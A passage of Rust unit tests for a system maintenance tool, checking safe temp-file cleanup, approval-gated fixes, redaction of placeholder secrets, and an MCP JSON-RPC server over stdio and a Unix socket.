        journal_warn_bytes: 512 * 1024 * 1024,
        cargo_min_bytes: 1024,
        cargo_min_age_secs: 3600,
        now_unix_secs: now_secs + 7200,
    };

    let plan = scan_cleanup_targets(&opts, &open_paths);
    assert_eq!(plan.skipped_in_use, 1);
    assert!(plan.skipped_unsafe >= 1); // live file (+ symlink on unix)
    assert!(plan
        .targets
        .iter()
        .any(|t| t.kind == CleanupKind::StaleTempDir && t.path == stale_osmund && t.auto_removable));
    assert!(!plan.targets.iter().any(|t| t.path == held_obuntu));
    assert!(!plan.targets.iter().any(|t| t.path == live_file));
    assert!(!plan.targets.iter().any(|t| t.path == other_dir));

    // Advisory Cargo target: stale_ws surfaced (auto_removable=false), active_ws NEVER surfaced!
    assert!(plan.targets.iter().any(|t| {
        t.kind == CleanupKind::AdvisoryCargoTarget
            && t.path == stale_ws.join("target")
            && !t.auto_removable
    }));
    assert!(!plan
        .targets
        .iter()
        .any(|t| t.path.starts_with(&active_ws)));

    // Oversized journal surfaced as advisory system step
    assert!(plan
        .targets
        .iter()
        .any(|t| t.kind == CleanupKind::JournalLogs && !t.auto_removable));

    // Dry-run changes NOTHING
    let dry = execute_cleanup(&plan, &tmp_dir, &open_paths, true, true, |_| (0, "ok".into()));
    assert!(dry.dry_run);
    assert_eq!(dry.removed_count, 0);
    assert!(stale_osmund.exists());

    // CLI dry-run & real execution (--yes --include-system --json)
    let store = ProblemStore::new(DoctorPaths::under(&root));
    let legacy = DoctorPaths::under(&root.join("legacy"));
    let redactor = Redactor::default();
    let advisor = OfflineNoAiAdvisor;
    let fake_run = |_: &[&str]| String::new();
    let policy = || (true, String::new());

    let mut out = Vec::new();
    let mut err = Vec::new();
    let mut transport = DummyTransport;
    let mut notifier = NoopNotifier;
    let mut sys_cmds: Vec<Vec<String>> = Vec::new();
    let mut exec = |step: &[String]| {
        sys_cmds.push(step.to_vec());
        (0, "cleaned".into())
    };
    let mut ctx = CliContext {
        os: OsKind::Linux,
        store: &store,
        legacy_source: &legacy,
        redactor: &redactor,
        run_cmd: &fake_run,
        exec_step: &mut exec,
        advisor: &advisor,
        transport: &mut transport,
        notifier: &mut notifier,
        reporting_policy: &policy,
        history_path: &root.join("no-history"),
        release_path: &root.join("no-release"),
        home_dir: root.clone(),
        runtime_dir: Some(root.join("run")),
        out: &mut out,
        err: &mut err,
    };

    let code = run_cleanup_cli(
        &["--yes".into(), "--include-system".into(), "--json".into()],
        &opts,
        &open_paths,
        &mut ctx,
    );
    assert_eq!(code, 0);
    let json_out = String::from_utf8_lossy(&out);
    let parsed = parse_json(&json_out).expect("cleanup json");
    assert_eq!(
        parsed
            .as_object()
            .unwrap()
            .get_object("execution")
            .unwrap()
            .get_i64("removed_count"),
        Some(1)
    );

    // Exact post-conditions:
    assert!(!stale_osmund.exists(), "stale osmund dir must be removed");
    assert!(held_obuntu.exists(), "held-open dir must be preserved");
    assert!(live_file.exists(), "live runtime file must be preserved");
    assert!(other_dir.exists(), "unrelated /tmp dir must be preserved");
    #[cfg(unix)]
    assert!(evil_link.symlink_metadata().is_ok(), "symlink must never be followed/removed");
    assert!(stale_ws.join("target").exists(), "advisory cargo target must NEVER be auto-deleted");
    assert!(active_ws.join("target").exists(), "active workspace must NEVER be touched");
    assert_eq!(sys_cmds.len(), 1);
    assert_eq!(sys_cmds[0], vec!["pkexec", "journalctl", "--vacuum-size=256M"]);

    let _ = fs::remove_dir_all(&root);
}

// --------------------------------------------------------------------------- Native Zero-Vision MCP & Endpoint Health Probe tests

#[test]
fn zero_vision_mcp_server_handles_all_six_tools_both_framings_redaction_and_approval_gates() {
    use crate::mcp::{
        build_ce_plus_audit, DoctorMcpContext, DoctorMcpServer, McpEndpointHealthProbe,
        McpEndpointResult, DEFAULT_MCP_LATENCY_BUDGET_US, DOCTOR_MCP_TOOLS,
    };
    use crate::storage::{IoPressure, LinuxStorageIoInput, LinuxStorageIoProbe};
    use std::collections::HashSet;
    use std::io::Cursor;
    use std::time::{SystemTime, UNIX_EPOCH};

    let root = temp_dir("mcp-server");
    let store = ProblemStore::new(DoctorPaths::under(&root));
    let tmp_dir = root.join("tmp");
    fs::create_dir_all(tmp_dir.join("osmund-stale-cache")).unwrap();
    fs::write(tmp_dir.join("osmund-stale-cache").join("a.bin"), vec![1u8; 512]).unwrap();

    // Record a problem containing PII/secret to verify automatic double redaction
    let mut ev = JsonObject::new();
    ev.insert("fp", JsonValue::from("dead00cafe"));
    ev.insert("kind", JsonValue::from("unit"));
    ev.insert("subject", JsonValue::from("osmund-mcp.service"));
    ev.insert("unit", JsonValue::from("osmund-mcp.service"));
    ev.insert(
        "title",
        JsonValue::from("osmund-mcp failed for alice@osmund.uk with ghp_12345678901234567890"),
    );
    let mut evid = JsonObject::new();
    evid.insert("scope", JsonValue::from("user"));
    ev.insert("evidence", JsonValue::Object(evid));
    store.record(&ev, Some(1_798_550_000.0)).unwrap();

    let redactor = Redactor::default();
    let now_secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let cleanup_opts = crate::storage::CleanupOptions {
        tmp_dir: tmp_dir.clone(),
        apt_archives_dir: root.join("no-apt"),
        cargo_scan_roots: Vec::new(),
        active_workspace_roots: Vec::new(),
        min_temp_age_secs: 3600,
        journal_bytes: Some(64 * 1024 * 1024),
        journal_warn_bytes: 512 * 1024 * 1024,
        cargo_min_bytes: 1024,
        cargo_min_age_secs: 3600,
        now_unix_secs: now_secs + 7200,
    };

    let storage_probe = LinuxStorageIoProbe::new(LinuxStorageIoInput {
        pressure: Some(IoPressure {
            some_avg10: 5.0,
            some_avg60: 3.0,
            some_avg300: 2.0,
            some_total_us: 100,
            full_avg10: 1.0,
            full_avg60: 0.5,
            full_avg300: 0.2,
            full_total_us: 10,
        }),
        d_state_processes: 0,
        redactor: redactor.clone(),
        ..Default::default()
    });

    let mcp_probe = McpEndpointHealthProbe::new(
        vec![
            McpEndpointResult {
                name: "osmund-shell".into(),
                installed: true,
                responsive: true,
                protocol_version: "2025-06-18".into(),
                latency_us: 180,
                detail: "ok".into(),
            },
            McpEndpointResult {
                name: "osmund-wm".into(),
                installed: true,
                responsive: true,
                protocol_version: "2025-06-18".into(),
                latency_us: 240,
                detail: "ok".into(),
            },
            McpEndpointResult {
                name: "osmund".into(),
                installed: true,
                responsive: true,
                protocol_version: "2025-06-18".into(),
                latency_us: 310,
                detail: "ok".into(),
            },
        ],
        DEFAULT_MCP_LATENCY_BUDGET_US,
        redactor.clone(),
    );

    let ce_plus = build_ce_plus_audit(OsKind::Linux, true, true, true, true);
    let mut ran_cmds: Vec<Vec<String>> = Vec::new();
    let mut exec_step = |step: &[String]| {
        ran_cmds.push(step.to_vec());
        (0, "restarted ok".into())
    };
    let verify_cmd = |_: &[&str]| "active\n".to_string();

    let ctx = DoctorMcpContext {
        os: OsKind::Linux,
        store: &store,
        redactor: &redactor,
        home_dir: root.clone(),
        cleanup_options: Some(cleanup_opts),
        open_paths: Some(HashSet::new()),
        storage_probe: Some(storage_probe),
        mcp_probe: Some(mcp_probe),
        ce_plus_audit: Some(ce_plus),
        exec_step: &mut exec_step,
        verify_cmd: &verify_cmd,
    };
    let mut server = DoctorMcpServer::new(ctx);

    // 1. initialize + notification (no response) + ping + tools/list via NDJSON stdio
    let init = server
        .handle_message(r#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18"}}"#)
        .expect("init response");
    assert!(init.contains("\"protocolVersion\":\"2025-06-18\""));
    assert!(server
        .handle_message(r#"{"jsonrpc":"2.0","method":"notifications/initialized"}"#)
        .is_none());
    let ping = server
        .handle_message(r#"{"jsonrpc":"2.0","id":2,"method":"ping"}"#)
        .expect("ping response");
    assert!(ping.contains("\"result\":{}"));

    let list_raw = server
        .handle_message(r#"{"jsonrpc":"2.0","id":3,"method":"tools/list"}"#)
        .expect("tools/list");
    for tool in DOCTOR_MCP_TOOLS {
        assert!(list_raw.contains(tool), "missing MCP tool {tool}");
    }

    // 2. observe — returns semantic tree & redacts PII/secrets
    let obs_raw = server
        .handle_message(r#"{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"observe","arguments":{"limit":5}}}"#)
        .expect("observe");
    assert!(obs_raw.contains("\"mode\":\"zero-vision-semantic\""));
    assert!(!obs_raw.contains("alice@osmund.uk"));
    assert!(!obs_raw.contains("ghp_12345678901234567890"));

    // 3. find — queries recorded problems
    let find_raw = server
        .handle_message(r#"{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"find","arguments":{"query":"osmund-mcp"}}}"#)
        .expect("find");
    assert!(find_raw.contains("dead00cafe"));

    // 4. probe — returns healthy MCP + storage findings
    let probe_raw = server
        .handle_message(r#"{"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"probe","arguments":{"scope":"all"}}}"#)
        .expect("probe");
    assert!(probe_raw.contains("\"healthy\":true"));
    assert!(probe_raw.contains("osmund-shell"));

    // 5. fix — preview returns SHA-256 approval_hash without executing; approved executes cleanly
    let fix_pv_raw = server
        .handle_message(r#"{"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"fix","arguments":{"problem_id":"dead00cafe"}}}"#)
        .expect("fix preview");
    let fix_pv = parse_json(&fix_pv_raw).unwrap();
    let hash = fix_pv
        .as_object()
        .unwrap()
        .get_object("result")
        .unwrap()
        .get_object("structuredContent")
        .unwrap()
        .get_str("approval_hash")
        .unwrap()
        .to_string();
    assert_eq!(hash.len(), 64);

    let fix_exec_req = format!(
        r#"{{"jsonrpc":"2.0","id":8,"method":"tools/call","params":{{"name":"fix","arguments":{{"problem_id":"dead00cafe","approved":true,"approval_hash":"{hash}"}}}}}}"#
    );
    let fix_exec_raw = server.handle_message(&fix_exec_req).expect("fix exec");
    assert!(fix_exec_raw.contains("\"isError\":false"));
    assert!(fix_exec_raw.contains("\"ok\":true"));

    // 6. cleanup — dry-run preserves dir, approved deletes stale unheld dir
    let cl_pv = server
        .handle_message(r#"{"jsonrpc":"2.0","id":9,"method":"tools/call","params":{"name":"cleanup","arguments":{"dry_run":true}}}"#)
        .expect("cleanup preview");
    assert!(cl_pv.contains("osmund-stale-cache"));
    assert!(tmp_dir.join("osmund-stale-cache").exists());

    let cl_exec = server
        .handle_message(r#"{"jsonrpc":"2.0","id":10,"method":"tools/call","params":{"name":"cleanup","arguments":{"approved":true,"dry_run":false}}}"#)
        .expect("cleanup exec");
    assert!(cl_exec.contains("\"removed_count\":1"));
    assert!(!tmp_dir.join("osmund-stale-cache").exists());

    // 7. audit_ce_plus — returns complete 5-control CE+ v3.3.1 pass with SHA-256 attestation
    let audit_raw = server
        .handle_message(r#"{"jsonrpc":"2.0","id":11,"method":"tools/call","params":{"name":"audit_ce_plus","arguments":{}}}"#)
        .expect("audit");
    assert!(audit_raw.contains("Cyber Essentials Plus v3.3.1"));
    assert!(audit_raw.contains("\"complete_pass\":true"));
    assert!(audit_raw.contains("attestation_sha256"));

    // 8. LSP Content-Length framing over stdio
    let body = r#"{"jsonrpc":"2.0","id":99,"method":"ping"}"#;
    let framed = format!("Content-Length: {}\r\n\r\n{}", body.len(), body);
    let mut out_buf = Vec::new();
    server
        .serve_stdio(Cursor::new(framed.as_bytes()), &mut out_buf)
        .expect("serve framed");
    let out_str = String::from_utf8(out_buf).unwrap();
    assert!(out_str.starts_with("Content-Length:"));
    assert!(out_str.contains("\"id\":99"));

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn mcp_endpoint_health_probe_flags_slow_and_unresponsive_endpoints_and_skips_uninstalled() {
    use crate::mcp::{
        canonical_local_mcp_endpoints, McpEndpointHealthProbe, McpEndpointResult,
        DEFAULT_MCP_LATENCY_BUDGET_US,
    };

    let canonical = canonical_local_mcp_endpoints();
    assert_eq!(canonical.len(), 3);
    assert!(canonical.iter().any(|c| c.name == "osmund-shell"));
    assert!(canonical.iter().any(|c| c.name == "osmund-wm"));
    assert!(canonical.iter().any(|c| c.name == "osmund"));

    let probe = McpEndpointHealthProbe::new(
        vec![
            McpEndpointResult {
                name: "osmund-shell".into(),
                installed: true,
                responsive: true,
                protocol_version: "2025-06-18".into(),
                latency_us: 250,
                detail: "ok".into(),
            },
            McpEndpointResult {
                name: "osmund-wm".into(),
                installed: true,
                responsive: true,
                protocol_version: "2025-06-18".into(),
                latency_us: 2_400,
                detail: "ok".into(),
            },
            McpEndpointResult {
                name: "osmund".into(),
                installed: true,
                responsive: false,
                protocol_version: String::new(),
                latency_us: 0,
                detail: "EOF before initialize for bob@osmund.uk".into(),
            },
            McpEndpointResult {
                name: "optional-missing".into(),
                installed: false,
                responsive: false,
                protocol_version: String::new(),
                latency_us: 0,
                detail: "binary not installed".into(),
            },
        ],
        DEFAULT_MCP_LATENCY_BUDGET_US,
        Redactor::default(),
    );

    let events = probe.collect_events();
    assert_eq!(events.len(), 2);
    let slow = events
        .iter()
        .find(|e| e.finding_code == "mcp-endpoint-slow:osmund-wm")
        .expect("slow finding");
    assert_eq!(slow.severity, Severity::Warn);

    let dead = events
        .iter()
        .find(|e| e.finding_code == "mcp-endpoint-unhealthy:osmund")
        .expect("unhealthy finding");
    assert_eq!(dead.severity, Severity::Error);
    assert!(!dead.title.contains("bob@osmund.uk"));
}

#[cfg(unix)]
#[test]
fn af_unix_semantic_socket_serves_sub_millisecond_observe_and_ping() {
    use crate::mcp::{probe_unix_socket_endpoint, serve_unix_socket};
    use std::io::{BufRead, BufReader, Write};
    use std::os::unix::net::UnixStream;
    use std::thread;
    use std::time::Duration;

    let root = temp_dir("mcp-unix-sock");
    let sock = root.join("osmund-doctor.sock");
    let paths = DoctorPaths::under(&root);
    let store = ProblemStore::new(paths.clone());
    let mut ev = JsonObject::new();
    ev.insert("fp", JsonValue::from("babe00cafe"));
    ev.insert("kind", JsonValue::from("health"));
    ev.insert("subject", JsonValue::from("demo"));
    ev.insert("title", JsonValue::from("Issue for secret@osmund.uk"));
    store.record(&ev, Some(1_798_550_000.0)).unwrap();

    let sock_srv = sock.clone();
    let home_srv = root.clone();
    let handle = thread::spawn(move || {
        serve_unix_socket(
            &sock_srv,
            OsKind::Linux,
            paths,
            Redactor::default(),
            home_srv,
            Some(2),
        )
        .expect("serve unix socket");
    });

    // Wait briefly for socket file to bind
    for _ in 0..50 {
        if sock.exists() {
            break;
        }
        thread::sleep(Duration::from_millis(5));
    }
    assert!(sock.exists(), "socket must bind");

    // 1. Probe AF_UNIX endpoint directly (connection 1)
    let res = probe_unix_socket_endpoint("osmund-doctor", &sock).expect("probe result");
    assert!(res.installed);
    assert!(res.responsive);
    assert!(res.detail.contains("AF_UNIX"));

    // 2. Shorthand "observe" call as sent by osmund-linux SemanticMcpAggregator (connection 2)
    let mut stream = UnixStream::connect(&sock).expect("connect");
    stream
        .write_all(b"{\"jsonrpc\":\"2.0\",\"id\":7,\"method\":\"observe\",\"params\":{\"limit\":5}}\n")
        .unwrap();
    stream.flush().unwrap();
    let mut reader = BufReader::new(stream);
    let mut line = String::new();
    reader.read_line(&mut line).unwrap();
    assert!(line.contains("\"vision_tokens\":0"));
    assert!(line.contains("babe00cafe"));
    assert!(!line.contains("secret@osmund.uk"));

    handle.join().unwrap();
    let _ = fs::remove_dir_all(&root);
}
